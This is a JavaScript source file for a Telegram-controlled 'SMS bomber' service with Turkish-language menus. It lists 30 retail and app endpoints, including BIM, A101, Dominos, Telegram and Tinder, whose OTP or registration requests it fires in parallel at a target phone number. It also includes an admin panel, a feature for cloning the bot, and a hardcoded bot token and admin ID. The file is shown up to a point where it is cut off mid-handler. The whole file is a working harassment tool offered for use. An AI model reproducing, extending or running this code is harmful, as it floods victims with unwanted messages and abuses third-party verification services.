/**
 * Supra Bomber v4 - Vercel API + Telegram Bot
 * SMS Bomber (30 servis) + Admin Panel + Clon Bot Yönetimi + Otomatik Domain
 */

// ============================================
// OTOMATİK DOMAIN
// ============================================
function getBaseUrl(req) {
  try {
    const proto = req.headers["x-forwarded-proto"] || "https";
    const host = req.headers["x-forwarded-host"] || req.headers["host"] || "localhost";
    return `${proto}://${host}`;
  } catch { return ""; }
}

// ============================================
// GİZLİ SABİTLER
// ============================================
const _0xk = "suprabomber2027pro";
const _0xb = "9213300254:AAHC5tQbQS5_0mW1uTlo713bo08J7rmqzls";
const _0xa = 8764246995;

// ============================================
// GLOBAL STATE
// ============================================
const BOT_KEYS = global.__BOT_KEYS__ || (global.__BOT_KEYS__ = new Map());
const CACHE = global.__CACHE__ || (global.__CACHE__ = new Map());
const PENDING = global.__PENDING__ || (global.__PENDING__ = new Map());
const AYARLAR = global.__AYARLAR__ || (global.__AYARLAR__ = { duyuru: "" });
const CACHE_TTL = 10 * 60 * 1000;

// ============================================
// BUTON STİLLERİ
// ============================================
const BTN_STYLES = { primary: "primary", success: "success", danger: "danger" };
function btn(text, data, style) {
  const b = { text, callback_data: data };
  if (style && BTN_STYLES[style]) b.style = style;
  return b;
}
function btnUrl(text, url, style) {
  const b = { text, url };
  if (style && BTN_STYLES[style]) b.style = style;
  return b;
}

// ============================================
// YARDIMCILAR
// ============================================
function rnd(n) { let s = ""; const c = "abcdefghijklmnopqrstuvwxyz0123456789"; for (let i = 0; i < n; i++) s += c[Math.floor(Math.random() * c.length)]; return s; }
function uuid() { return "xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx".replace(/[xy]/g, c => { const r = Math.random() * 16 | 0; return (c === "x" ? r : (r & 0x3 | 0x8)).toString(16); }); }

async function postJson(url, body, extraHeaders) {
  try {
    const r = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json", "User-Agent": "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36", ...(extraHeaders || {}) },
      body: JSON.stringify(body),
    });
    return { status: r.status, text: await r.text() };
  } catch (e) { return { status: 0, text: "", error: e.message }; }
}
async function postForm(url, body, extraHeaders) {
  try {
    const r = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36", ...(extraHeaders || {}) },
      body: new URLSearchParams(body).toString(),
    });
    return { status: r.status, text: await r.text() };
  } catch (e) { return { status: 0, text: "", error: e.message }; }
}
async function getUrl(url, extraHeaders) {
  try {
    const r = await fetch(url, {
      headers: { "User-Agent": "Mozilla/5.0 (Linux; Android 10) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36", ...(extraHeaders || {}) },
    });
    return { status: r.status, text: await r.text() };
  } catch (e) { return { status: 0, text: "", error: e.message }; }
}

// ============================================
// 30 SMS SERVİSİ
// ============================================
const SMS_SERVICES = [
  { key: "bim", name: "BIM", icon: "🛒", run: async (n) => {
    const r = await postJson("https://bim.veesk.net/service/v1.0/account/login", { phone: `90${n}` });
    return r.status === 200;
  }},
  { key: "sok", name: "Şok", icon: "🏪", run: async (n) => {
    const r = await postJson("https://api.ceptesok.com/api/users/sendsms", { mobileNumber: `0${n}`, msisdn: `0${n}` });
    return r.status === 200;
  }},
  { key: "a101", name: "A101", icon: "🏬", run: async (n) => {
    const r = await postJson("https://www.a101.com.tr/users/otp-login/", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "kahve", name: "Kahve Dünyası", icon: "☕", run: async (n) => {
    const r = await postJson("https://api.kahvedunyasi.com/api/v1/auth/account/register/phone-number", { phone: `90${n}`, countryCode: "TR" });
    return r.status === 200 || r.status === 201;
  }},
  { key: "englishhome", name: "English Home", icon: "🏠", run: async (n) => {
    const r = await postJson("https://www.englishhome.com/api/member/sendOtp", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "marti", name: "Martı", icon: "🛴", run: async (n) => {
    const r = await postJson("https://customer.martiscooter.com/v13/scooter/dispatch/customer/signin", { phoneNumber: `+90${n}` }, { "Language": "tr" });
    return r.status === 200;
  }},
  { key: "hop", name: "Hop", icon: "🟣", run: async (n) => {
    const r = await postJson("https://api.hoplagit.com/v1/auth:reqSMS", { phone: `+90${n}` });
    return r.status === 200;
  }},
  { key: "karma", name: "Karma", icon: "🎯", run: async (n) => {
    const r = await postJson("https://api.gokarma.app/v1/auth/send-sms", { phoneNumber: `90${n}`, type: "REGISTER", deviceId: rnd(16), language: "tr-TR" });
    return r.status === 201 || r.status === 200;
  }},
  { key: "gofody", name: "GoFody", icon: "🍔", run: async (n) => {
    const r = await postJson("https://backend.gofody.com/api/v1/enduser/register/", { country_code: "90", phone: n });
    try { const j = JSON.parse(r.text); return j.success === true; } catch { return false; }
  }},
  { key: "saka", name: "Saka", icon: "🚗", run: async (n) => {
    const r = await postJson("https://mobilcrm2.saka.com.tr/api/customer/login", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "filemarket", name: "File Market", icon: "🥩", run: async (n) => {
    const r = await postJson("https://api.filemarket.com.tr/v1/otp/send", { mobilePhoneNumber: `90${n}` });
    try { const j = JSON.parse(r.text); return j.data === "200 OK"; } catch { return r.status === 200; }
  }},
  { key: "anadolu", name: "Anadolu", icon: "🏛️", run: async (n) => {
    const s = String(n);
    const r = await getUrl(`https://www.anadolu.com.tr/mobil/OneriSms2.php?numara=${s.slice(0,3)}${s.slice(3,6)}${s.slice(6,8)}${s.slice(8,10)}`);
    return r.status === 200;
  }},
  { key: "wmf", name: "WMF", icon: "🍳", run: async (n) => {
    const r = await postJson("https://www.wmf.com.tr/users/register/", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "gratis", name: "Gratis", icon: "💄", run: async (n) => {
    const r = await postJson("https://ivt.mobildev.com/data/0e80tyg8", { phone: `90${n}` });
    return r.status === 200;
  }},
  { key: "koctas", name: "Koçtaş", icon: "🔨", run: async (n) => {
    const r = await postForm("https://occ2.koctas.com.tr/koctaswebservices/v2/koctas/registerParo/get-register-parocard-otp", { phone: `90${n}` });
    return r.status === 200;
  }},
  { key: "n11", name: "N11", icon: "🛍️", run: async (n) => {
    const r = await postJson("https://mobileapi.n11.com/mobileapi/rest/v2/msisdn-verification/init-verification", { msisdn: `90${n}` });
    return r.status === 200;
  }},
  { key: "evidea", name: "Evidea", icon: "🏡", run: async (n) => {
    const r = await postJson("https://www.evidea.com/users/register/", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "madamecoco", name: "Madame Coco", icon: "👗", run: async (n) => {
    const r = await postJson("https://www.madamecoco.com/users/registration/", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "vakko", name: "Vakko", icon: "👜", run: async (n) => {
    const r = await postJson("https://www.vakko.com/users/register/", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "bubilet", name: "Bubilet", icon: "🎫", run: async (n) => {
    const r = await postJson("https://apiv2.bubilet.com.tr/api/Uye/Kayit", { Telefon: `0${n}` });
    return r.status === 200;
  }},
  { key: "tazedirekt", name: "Taze Direkt", icon: "🥬", run: async (n) => {
    const r = await postJson("https://www.tazedirekt.com/rest/users/register/otp", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "abantsu", name: "Abant Su", icon: "💧", run: async (n) => {
    const r = await postJson("https://siparis.abantsu.com.tr/Account/Register", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "ofix", name: "Ofix", icon: "🖨️", run: async (n) => {
    const r = await postJson("https://apiv4.ofix.com/account-gate/v1/Account/create", { phone: `90${n}` });
    return r.status === 200;
  }},
  { key: "money", name: "Money", icon: "💳", run: async (n) => {
    const r = await postForm("https://www.money.com.tr/Register/ValidateAndSendOTP", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "mavi", name: "Mavi", icon: "👖", run: async (n) => {
    const r = await postForm("https://www.mavi.com/register/newcustomer", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "subaru", name: "Subaru", icon: "🚙", run: async (n) => {
    const r = await postForm("https://subaru.com.tr/Form/VerifyToCRM", { phone: `0${n}` });
    return r.status === 200;
  }},
  { key: "icq", name: "ICQ", icon: "💬", run: async (n) => {
    const r = await postForm("https://www.icq.com/smsreg/requestPhoneValidation.php", { phone: `90${n}`, locale: "tr" });
    return r.status === 200;
  }},
  { key: "telegram", name: "Telegram", icon: "✈️", run: async (n) => {
    const r = await postForm("https://my.telegram.org/auth/send_password", { phone: `+90${n}` });
    return r.status === 200;
  }},
  { key: "dominos", name: "Dominos", icon: "🍕", run: async (n) => {
    const r = await postJson("https://frontend.dominos.com.tr/api/customer/sendOtp", { phone: `90${n}` });
    return r.status === 200;
  }},
  { key: "tinder", name: "Tinder", icon: "🔥", run: async (n) => {
    const r = await postJson("https://api.gotinder.com/v2/auth/sms/send?auth_type=sms&locale=tr", { phone_number: `+90${n}` });
    return r.status === 200;
  }},
];

// ============================================
// BOMBER ÇALIŞTIR
// ============================================
async function bomberCalistir(number, seciliServisler) {
  const temiz = String(number).replace(/\D/g, "");
  if (temiz.length < 10) return { error: "Geçersiz numara (10 hane olmalı)" };
  const n = temiz.slice(-10);
  const secili = seciliServisler && seciliServisler.length > 0
    ? SMS_SERVICES.filter(s => seciliServisler.includes(s.key))
    : SMS_SERVICES;
  const sonuclar = await Promise.all(secili.map(async (s) => {
    try {
      const ok = await s.run(n);
      return { key: s.key, name: s.name, icon: s.icon, basarili: ok };
    } catch {
      return { key: s.key, name: s.name, icon: s.icon, basarili: false };
    }
  }));
  return {
    numara: n,
    servisler: sonuclar,
    basarili: sonuclar.filter(x => x.basarili).length,
    toplam: sonuclar.length,
  };
}

// ============================================
// CACHE
// ============================================
function cacheAl(k) {
  const item = CACHE.get(k);
  if (!item) return null;
  if (Date.now() - item.zaman > CACHE_TTL) { CACHE.delete(k); return null; }
  return item.veri;
}
function cacheKoy(k, v) {
  CACHE.set(k, { veri: v, zaman: Date.now() });
  if (CACHE.size > 2000) CACHE.delete(CACHE.keys().next().value);
}

// ============================================
// TELEGRAM HELPERS
// ============================================
async function tgApi(token, method, data) {
  try {
    const r = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST", headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
    });
    return await r.json();
  } catch { return { ok: false }; }
}
async function tgSend(token, chatId, text, keyboard) {
  const body = { chat_id: chatId, text, parse_mode: "Markdown", disable_web_page_preview: true };
  if (keyboard) body.reply_markup = keyboard;
  const r = await tgApi(token, "sendMessage", body);
  if (!r.ok && text.length > 4000) {
    body.text = text.slice(0, 4000);
    return tgApi(token, "sendMessage", body);
  }
  return r;
}
async function tgGetMe(token) {
  try { const r = await fetch(`https://api.telegram.org/bot${token}/getMe`); const d = await r.json(); return d.ok ? d.result : null; } catch { return null; }
}

async function webhookKontrolEt(botToken, baseUrl) {
  try {
    const expectedUrl = `${baseUrl}/api/sorgu?bot=${encodeURIComponent(botToken)}`;
    const infoR = await fetch(`https://api.telegram.org/bot${botToken}/getWebhookInfo`);
    const info = await infoR.json();
    const needsFix = !info.ok || !info.result.url || info.result.url !== expectedUrl || info.result.last_error_message;
    if (needsFix) {
      await tgApi(botToken, "setWebhook", { url: expectedUrl, allowed_updates: ["message", "callback_query"], drop_pending_updates: true });
      return true;
    }
    return false;
  } catch {
    try {
      const expectedUrl = `${baseUrl}/api/sorgu?bot=${encodeURIComponent(botToken)}`;
      await tgApi(botToken, "setWebhook", { url: expectedUrl, allowed_updates: ["message", "callback_query"] });
      return true;
    } catch { return false; }
  }
}

// ============================================
// KANALLAR
// ============================================
const KANAL = "https://t.me/suprasorgu";
const DESTEK = "https://t.me/suprapanel";
const DIGER_KANALLAR = "https://t.me/addlist/dcUuuJ_kp6g1MTU0";
const KANAL_USERNAME = "@suprasorgu";
const DESTEK_USERNAME = "@suprapanel";

// ============================================
// MENÜLER
// ============================================
function botMenu(showAdmin) {
  const rows = [
    [btn("💣 TÜM SERVİSLERE GÖNDER", "bomber:tumu", "danger")],
    [btn("🎯 SERVİS SEÇEREK GÖNDER", "bomber:sec", "success")],
    [btnUrl("🆘 Destek", DESTEK, "danger"), btnUrl("📢 Kanal", KANAL, "success")],
    [btnUrl("📚 Diğer Kanallarımız", DIGER_KANALLAR, "primary")],
    [btn("🤖 Clon Bot Oluştur", "clon:olustur", "success")],
    [btn("⚡ Bilgi", "info", "primary")],
  ];
  if (showAdmin) rows.push([btn("👑 ADMIN PANEL", "adm:panel", "danger")]);
  return { inline_keyboard: rows };
}

function servisSecMenu() {
  const rows = [];
  for (let i = 0; i < SMS_SERVICES.length; i += 3) {
    const row = [];
    for (let j = 0; j < 3 && i + j < SMS_SERVICES.length; j++) {
      const s = SMS_SERVICES[i + j];
      row.push(btn(`${s.icon} ${s.name}`, `bomber:tek:${s.key}`, "primary"));
    }
    rows.push(row);
  }
  rows.push([btn("🔙 Geri", "ana_menu", "danger")]);
  return { inline_keyboard: rows };
}

function sonucSonrasiMenu(showAdmin) {
  const rows = [
    [btn("💣 Tekrar Tümü", "bomber:tumu", "danger"), btn("🎯 Servis Seç", "bomber:sec", "success")],
    [btn("🏠 Ana Menü", "ana_menu", "primary")],
  ];
  if (showAdmin) rows.push([btn("👑 ADMIN PANEL", "adm:panel", "danger")]);
  return { inline_keyboard: rows };
}

function karsilamaMesaji(botName) {
  return (
    `⚡ *${botName || "SUPRA SMS BOMBER"}*\n\n` +
    `✅ *Sistem Aktif*\n\n` +
    `💣 *Özellikler:*\n` +
    `• 🚀 ${SMS_SERVICES.length} farklı SMS servisi\n` +
    `• 🎯 Tek veya tümüne gönderim\n` +
    `• 🌐 7/24 sınırsız çalışır\n` +
    `• ⚡ Paralel gönderim\n` +
    `• 🔒 Güvenli & gizli\n` +
    `• 🤖 Kendi clon botunu oluştur\n\n` +
    (AYARLAR.duyuru ? `📢 *DUYURU:*\n${AYARLAR.duyuru}\n\n` : "") +
    `📋 Aşağıdan başla:\n👇`
  );
}

// ============================================
// ADMIN MENÜ
// ============================================
function adminMenu() {
  return {
    inline_keyboard: [
      [btn("📢 Duyuru Yap", "adm:duyuru", "success"), btn("📢 Duyuru Gör", "adm:duyurugor", "primary")],
      [btn("🗑️ Duyuru Sil", "adm:duyurusil", "danger"), btn("📊 İstatistik", "adm:stat", "primary")],
      [btn("🤖 Clon Botlar", "adm:botlar", "primary"), btn("➕ Bot Ekle", "adm:botekle", "success")],
      [btn("📡 Bot Bilgisi", "adm:botinfo", "primary"), btn("🧹 Cache Temizle", "adm:cache", "danger")],
      [btn("🌐 Domain", "adm:domain", "primary"), btn("📋 Servis Listesi", "adm:servisler", "success")],
      [btn("🏠 Ana Menü", "ana_menu", "primary")],
    ],
  };
}

function botYonetMenu() {
  return {
    inline_keyboard: [
      [btn("▶️ Başlat", "adm:botbaslat", "success"), btn("⏸️ Durdur", "adm:botdurdur", "danger")],
      [btn("🗑️ Sil", "adm:botsil", "danger"), btn("🔄 Yenile", "adm:botlar", "primary")],
      [btn("⬅️ Admin", "adm:panel", "primary")],
    ],
  };
}

// ============================================
// ADMIN INPUT
// ============================================
async function handleAdminInput(botToken, chatId, waiting, text, baseUrl, res) {
  const tip = waiting.admin;
  if (tip === "duyuru") {
    AYARLAR.duyuru = text === "sil" ? "" : text;
    await tgSend(botToken, chatId, text === "sil" ? "✅ Duyuru silindi." : `✅ Duyuru ayarlandı:\n\n${text}`, adminMenu());
  }
  else if (tip === "botekle") {
    const info = await tgGetMe(text);
    if (!info) {
      await tgSend(botToken, chatId, "❌ Geçersiz token!", adminMenu());
    } else {
      const wh = await tgApi(text, "setWebhook", { url: `${baseUrl}/api/sorgu?bot=${encodeURIComponent(text)}`, allowed_updates: ["message", "callback_query"] });
      if (wh.ok) {
        BOT_KEYS.set(text, { name: info.username, first_name: info.first_name, olusturma: new Date().toISOString(), aktif: true });
        await tgSend(botToken, chatId, `✅ Bot eklendi: @${info.username}`, adminMenu());
      } else {
        await tgSend(botToken, chatId, `❌ Webhook hatası: ${wh.description || ""}`, adminMenu());
      }
    }
  }
  else if (tip === "botbaslat" || tip === "botdurdur" || tip === "botsil") {
    const idx = parseInt(text) - 1;
    const entries = [...BOT_KEYS.entries()];
    if (isNaN(idx) || !entries[idx]) {
      await tgSend(botToken, chatId, "❌ Geçersiz numara!", adminMenu());
      return res.status(200).json({ ok: true });
    }
    const [targetToken, targetInfo] = entries[idx];
    if (tip === "botbaslat") {
      await tgApi(targetToken, "setWebhook", { url: `${baseUrl}/api/sorgu?bot=${encodeURIComponent(targetToken)}`, allowed_updates: ["message", "callback_query"] });
      BOT_KEYS.set(targetToken, { ...targetInfo, aktif: true });
      await tgSend(botToken, chatId, `✅ @${targetInfo.name} başlatıldı`, adminMenu());
    } else if (tip === "botdurdur") {
      await tgApi(targetToken, "deleteWebhook", {});
      BOT_KEYS.set(targetToken, { ...targetInfo, aktif: false });
      await tgSend(botToken, chatId, `⏸️ @${targetInfo.name} durduruldu`, adminMenu());
    } else {
      await tgApi(targetToken, "deleteWebhook", {});
      BOT_KEYS.delete(targetToken);
      await tgSend(botToken, chatId, `🗑️ @${targetInfo.name} silindi`, adminMenu());
    }
  }
  return res.status(200).json({ ok: true });
}

// ============================================
// BOMBER MESAJ OLUŞTUR
// ============================================
function bomberSonucMesaji(sonuc) {
  const satirlar = sonuc.servisler.map(s =>
    `${s.icon} *${s.name}*: ${s.basarili ? "✅" : "❌"}`
  ).join("\n");
  const basariOran = Math.round((sonuc.basarili / sonuc.toplam) * 100);
  return (
    `💣 *SMS BOMBER SONUCU*\n\n` +
    `📱 *Numara:* \`${sonuc.numara}\`\n` +
    `📊 *Başarı:* ${sonuc.basarili}/${sonuc.toplam} (${basariOran}%)\n\n` +
    `*SERVİSLER:*\n${satirlar}\n\n` +
    `═══════════════════════════════════════════════\n` +
    `📢 ${KANAL_USERNAME} | 🆘 ${DESTEK_USERNAME}`
  );
}

// ============================================
// HANDLER
// ============================================
export default async function handler(req, res) {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  if (req.method === "OPTIONS") return res.status(200).end();

  const baseUrl = getBaseUrl(req);
  const apiKey = req.query.api;
  const userKey = req.query.key;
  const botToken = req.query.bot;

  // ========== POST - WEBHOOK ==========
  if (req.method === "POST") {
    try {
      let body = req.body;
      if (typeof body === "string") body = JSON.parse(body);
      const update = body;
      if (!botToken) return res.status(200).json({ ok: true });

      const isAnaBot = botToken === _0xb;

      if (!BOT_KEYS.has(botToken)) {
        const info = await tgGetMe(botToken);
        if (info) BOT_KEYS.set(botToken, { name: info.username, first_name: info.first_name, olusturma: new Date().toISOString(), aktif: true });
      }
      webhookKontrolEt(botToken, baseUrl).catch(() => {});

      const botInfo = BOT_KEYS.get(botToken);
      const botName = botInfo?.first_name || botInfo?.name || (isAnaBot ? "SUPRA SMS BOMBER" : "CLON BOMBER");

      // ---- MESAJ ----
      if (update.message) {
        const chatId = update.message.chat.id;
        const text = (update.message.text || "").trim();
        const isAdmin = String(chatId) === String(_0xa) && isAnaBot;

        if (text === "/start" || text.startsWith("/start ")) {
          await tgSend(botToken, chatId, karsilamaMesaji(isAnaBot ? "SUPRA SMS BOMBER" : botName), botMenu(isAdmin));
          return res.status(200).json({ ok: true });
        }

        if (text === "/admin" && isAdmin) {
          await tgSend(botToken, chatId, "👑 *ADMIN PANEL*\n\nAşağıdan seçim yap:", adminMenu());
          return res.status(200).json({ ok: true });
        }

        if (text === "/help") {
          await tgSend(botToken, chatId,
            `🆘 *YARDIM*\n\n▪️ "Tüm Servislere Gönder" veya "Servis Seçerek Gönder"\n▪️ Numara gir (10 hane, başında 0 olmadan)\n▪️ ${SMS_SERVICES.length} servis destekleniyor\n▪️ Clon bot için "Clon Bot Oluştur"\n\n📢 ${KANAL_USERNAME}\n🆘 ${DESTEK_USERNAME}`,
            botMenu(isAdmin));
          return res.status(200).json({ ok: true });
        }

        const waitKey = `${botToken}_${chatId}`;
        const waiting = PENDING.get(waitKey);

        if (waiting) {
          PENDING.delete(waitKey);

          if (typeof waiting === "object" && waiting.admin) {
            return await handleAdminInput(botToken, chatId, waiting, text, baseUrl, res);
          }

          // CLON
          if (typeof waiting === "object" && waiting.clon) {
            const info = await tgGetMe(text);
            if (!info) {
              await tgSend(botToken, chatId, "❌ *Geçersiz token!*\n\nBotFather'dan aldığın token'ı kontrol et.\n\nFormat: `123456789:ABCdef...`", botMenu(isAdmin));
              return res.status(200).json({ ok: true });
            }
            const wh = await tgApi(text, "setWebhook", {
              url: `${baseUrl}/api/sorgu?bot=${encodeURIComponent(text)}`,
              allowed_updates: ["message", "callback_query"],
            });
            if (wh.ok) {
              BOT_KEYS.set(text, {
                name: info.username, first_name: info.first_name,
                olusturma: new Date().toISOString(), aktif: true, sahip: chatId,
              });
              await tgSend(botToken, chatId,
                `✅ *CLON BOT OLUŞTURULDU!*\n\n` +
                `🤖 *İsim:* ${info.first_name || info.username}\n` +
                `📛 *Username:* @${info.username}\n` +
                `🔑 *Token:* \`${text}\`\n\n` +
                `📌 *Şimdi git:* https://t.me/${info.username}\n` +
                `Ve /start yaz — SMS bomber hazır!\n\n` +
                `🛡️ Bot tamamen aktif.`,
                botMenu(isAdmin)
              );
            } else {
              await tgSend(botToken, chatId, `❌ Webhook kurulamadı: ${wh.description || "Bilinmeyen hata"}`, botMenu(isAdmin));
            }
            return res.status(200).json({ ok: true });
          }

          // BOMBER - tümü
          if (waiting === "bomber:tumu") {
            await tgSend(botToken, chatId, `⏳ *Tüm servislere gönderiliyor...*\n_${SMS_SERVICES.length} servis paralel çalışıyor_`);
            const sonuc = await bomberCalistir(text);
            if (sonuc.error) {
              await tgSend(botToken, chatId, `❌ ${sonuc.error}`, botMenu(isAdmin));
              return res.status(200).json({ ok: true });
            }
            await tgSend(botToken, chatId, bomberSonucMesaji(sonuc), sonucSonrasiMenu(isAdmin));
            return res.status(200).json({ ok: true });
          }

          // BOMBER - tek servis
          if (typeof waiting === "object" && waiting.bomberTek) {
            const sKey = waiting.bomberTek;
            const s = SMS_SERVICES.find(x => x.key === sKey);
            if (!s) {
              await tgSend(botToken, chatId, "❌ Servis bulunamadı", botMenu(isAdmin));
              return res.status(200).json({ ok: true });
            }
            await tgSend(botToken, chatId, `⏳ *${s.icon} ${s.name}* servisine gönderiliyor...`);
            const sonuc = await bomberCalistir(text, [sKey]);
            if (sonuc.error) {
              await tgSend(botToken, chatId, `❌ ${sonuc.error}`, botMenu(isAdmin));
              return res.status(200).json({ ok: true });
            }
            const ok = sonuc.servisler[0]?.basarili;
            await tgSend(botToken, chatId,
              `${ok ? "✅" : "❌"} *${s.icon} ${s.name}*\n\n📱 \`${sonuc.numara}\`\n📊 ${ok ? "Başarılı" : "Başarısız"}\n\n📢 ${KANAL_USERNAME} | 🆘 ${DESTEK_USERNAME}`,
              sonucSonrasiMenu(isAdmin));
            return res.status(200).json({ ok: true });
          }
        }

        await tgSend(botToken, chatId, `❌ *Bilinmeyen komut!*\n\nMenü: /start`, botMenu(isAdmin));
        return res.status(200).json({ ok: true });
      }

      // ---- CALLBACK ----
      if (update.callback_query) {
        const cb = update.callback_query;
        const chatId = cb.message.chat.id;
        const data = cb.data;
        const isAdmin = String(chatId) === String(_0xa) && isAnaBot;
        await tgApi(botToken, "answerCallbackQuery", { callback_query_id: cb.id });

        if (data === "ana_menu") {
          await tgSend(botToken, chatId, karsilamaMesaji(isAnaBot ? "SUPRA SMS BOMBER" : botName), botMenu(isAdmin));
          return res.status(200).json({ ok: true });
        }

        if (data === "info") {
          const list = SMS_SERVICES.map(s => `${s.icon} ${s.name}`).join(", ");
          await tgSend(botToken, chatId,
            `⚡ *SİSTEM BİLGİSİ*\n\n💣 SMS Servis: ${SMS_SERVICES.length}\n🌐 7/24 Aktif\n📊 Sınırsız\n🔒 Güvenli\n🤖 Clon Bot: Destekli\n\n*SERVİSLER:*\n${list}\n\n📢 ${KANAL_USERNAME}\n🆘 ${DESTEK_USERNAME}`,
            botMenu(isAdmin));
          return res.status(200).json({ ok: true });
        }

        // BOMBER TÜMÜ
        if (data === "bomber:tumu") {
          PENDING.set(`${botToken}_${chatId}`, "bomber:tumu");
          await tgSend(botToken, chatId,
            `💣 *TÜM SERVİSLERE GÖNDER*\n\n` +
            `📱 *Numara gönder* (10 hane, başında 0 olmadan)\n\n` +
            `📌 *Örnek:* \`5551234567\`\n\n` +
            `⚡ ${SMS_SERVICES.length} servise aynı anda gönderilecek.`,
            botMenu(isAdmin));
          return res.status(200).json({ ok: true });
        }

        // BOMBER SERVİS SEÇ
        if (data === "bomber:sec") {
          await tgSend(botToken, chatId,
            `🎯 *SERVİS SEÇ*\n\nHangi servise göndermek istiyorsun?\n\n💡 ${SMS_SERVICES.length} servis mevcut`,
            servisSecMenu());
          return res.status(200).json({ ok: true });
        }

        // BOMBER TEK SERVİS
        if (data.startsWith("bomber:tek:")) {
          const sKey = data.slice(11);
          const s = SMS_SERVICES.find(x => x.key === sKey);
          if (!s) return res.status(200).json({ ok: true });
          PENDING.set(`${botToken}_${chatId}`, { bomberTek: sKey });
          await tgSend(botToken, chatId,
            `${s.icon} *${s.name}*\n\n📱 *Numara gönder* (10 hane)\n\n📌 *Örnek:* \`5551234567\``,
            botMenu(isAdmin));
          return res.status(200).json({ ok: true });
        }

        // CLON
        if (data === "clon:olustur") {
          PENDING.set(`${botToken}_${chatId}`, { clon: true });
          await tgSend(botToken, chatId,
            `🤖 *CLON BOT OLUŞTUR*\n\n` +
            `1️⃣ Telegram'da @BotFather'a git\n` +
            `2️⃣ /newbot yaz\n` +
            `3️⃣ İsim ve username belirle\n` +
            `4️⃣ Sana verilen *token*'ı buraya gönder\n\n` +
            `📌 *Format:*\n\`123456789:ABCdefGHIjklMNOpqrSTUvwxYZ\`\n\n` +
            `⚠️ Token gizli tutulur.`,
            botMenu(isAdmin));
          return res.status(200).json({ ok: true });
        }

        // ADMIN
        if (data.startsWith("adm:")) {
          if (!isAdmin) {
            await tgSend(botToken, chatId, "⛔ Bu komut sadece admin içindir.");
            return res.status(200).json({ ok: true });
          }
          const sub = data.slice(4);

          if (sub === "panel") {
            await tgSend(botToken, chatId, "👑 *ADMIN PANEL*\n\nAşağıdan seçim yap:", adminMenu());
            return res.status(200).json({ ok: true });
          }
          if (sub === "duyuru") {
            PENDING.set(`${botToken}_${chatId}`, { admin: "duyuru" });
            await tgSend(botToken, chatId, "📢 *Duyuru Metnini Gönder*\n\nBoş göndermek için `sil` yaz.");
            return res.status(200).json({ ok: true });
          }
          if (sub === "duyurugor") {
            await tgSend(botToken, chatId, AYARLAR.duyuru ? `📢 *AKTİF DUYURU:*\n\n${AYARLAR.duyuru}` : "📢 *Aktif duyuru yok.*", adminMenu());
            return res.status(200).json({ ok: true });
          }
          if (sub === "duyurusil") {
            AYARLAR.duyuru = "";
            await tgSend(botToken, chatId, "✅ Duyuru silindi.", adminMenu());
            return res.status(200).json({ ok: true });
          }
          if (sub === "botlar") {
            if (BOT_KEYS.size === 0) {
              await tgSend(botToken, chatId, "🤖 *Clon Bot Yok*\n\n'Bot Ekle' butonunu kullan.", botYonetMenu());
            } else {
              const list = [...BOT_KEYS.entries()].map(([t, b], i) =>
                `${i + 1}. @${b.name || "?"} ${b.aktif === false ? "⏸️" : "✅"}\n\`${t.slice(0, 20)}...\``
              ).join("\n\n");
              await tgSend(botToken, chatId, `🤖 *CLON BOTLAR (${BOT_KEYS.size})*\n\n${list}`, botYonetMenu());
            }
            return res.status(200).json({ ok: true });
          }
          if (sub === "botekle") {
            PENDING.set(`${botToken}_${chatId}`, { admin: "botekle" });
            await tgSend(botToken, chatId, "➕ *BOT EKLE*\n\nBot token'ını gönder:\n`123456:ABC-DEF...`");
            return res.status(200).json({ ok: true });
          }
          if (sub === "stat") {
            await tgSend(botToken, chatId,
              `📊 *İSTATİSTİK*\n\n🤖 Clon Bot: \`${BOT_KEYS.size}\`\n💾 Cache: \`${CACHE.size}\`\n📢 Duyuru: ${AYARLAR.duyuru ? "Aktif" : "Yok"}\n💣 SMS Servis: \`${SMS_SERVICES.length}\``);
            return res.status(200).json({ ok: true });
          }
          if (sub === "botinfo") {
            const me = await tgGetMe(botToken);
            await tgSend(botToken, chatId,
              `📡 *BOT BİLGİSİ*\n\n🤖 İsim: ${me?.first_name || "?"}\n📛 Username: @${me?.username || "?"}\n🆔 ID: \`${me?.id || "?"}\`\n🌐 Webhook: \`${baseUrl}/api/sorgu\``);
            return res.status(200).json({ ok: true });
          }
          if (sub === "cache") {
            const size = CACHE.size;
            CACHE.clear();
            await tgSend(botToken, chatId, `🧹 Cache temizlendi (\`${size}\` kayıt)`, adminMenu());
            return res.status(200).json({ ok: true });
          }
          if (sub === "domain") {
            await tgSend(botToken, chatId, `🌐 *DOMAIN*\n\nOtomatik algılanan:\n\`${baseUrl}\`\n\nWebhook:\n\`${baseUrl}/api/sorgu?bot=TOKEN\``);
            return res.status(200).json({ ok: true });
          }
          if (sub === "servisler") {
            const list = SMS_SERVICES.map((s, i) => `${i + 1}. ${s.icon} \`${s.key}\` — ${s.name}`).join("\n");
            await tgSend(botToken, chatId, `📋 *SMS SERVİSLERİ (${SMS_SERVICES.length})*\n\n${list}`, adminMenu());
            return res.status(200).json({ ok: true });
          }
          if (sub === "botbaslat" || sub === "botdurdur" || sub === "botsil") {
            if (BOT_KEYS.size === 0) {
              await tgSend(botToken, chatId, "🤖 Hiç clon bot yok.");
              return res.status(200).json({ ok: true });
            }
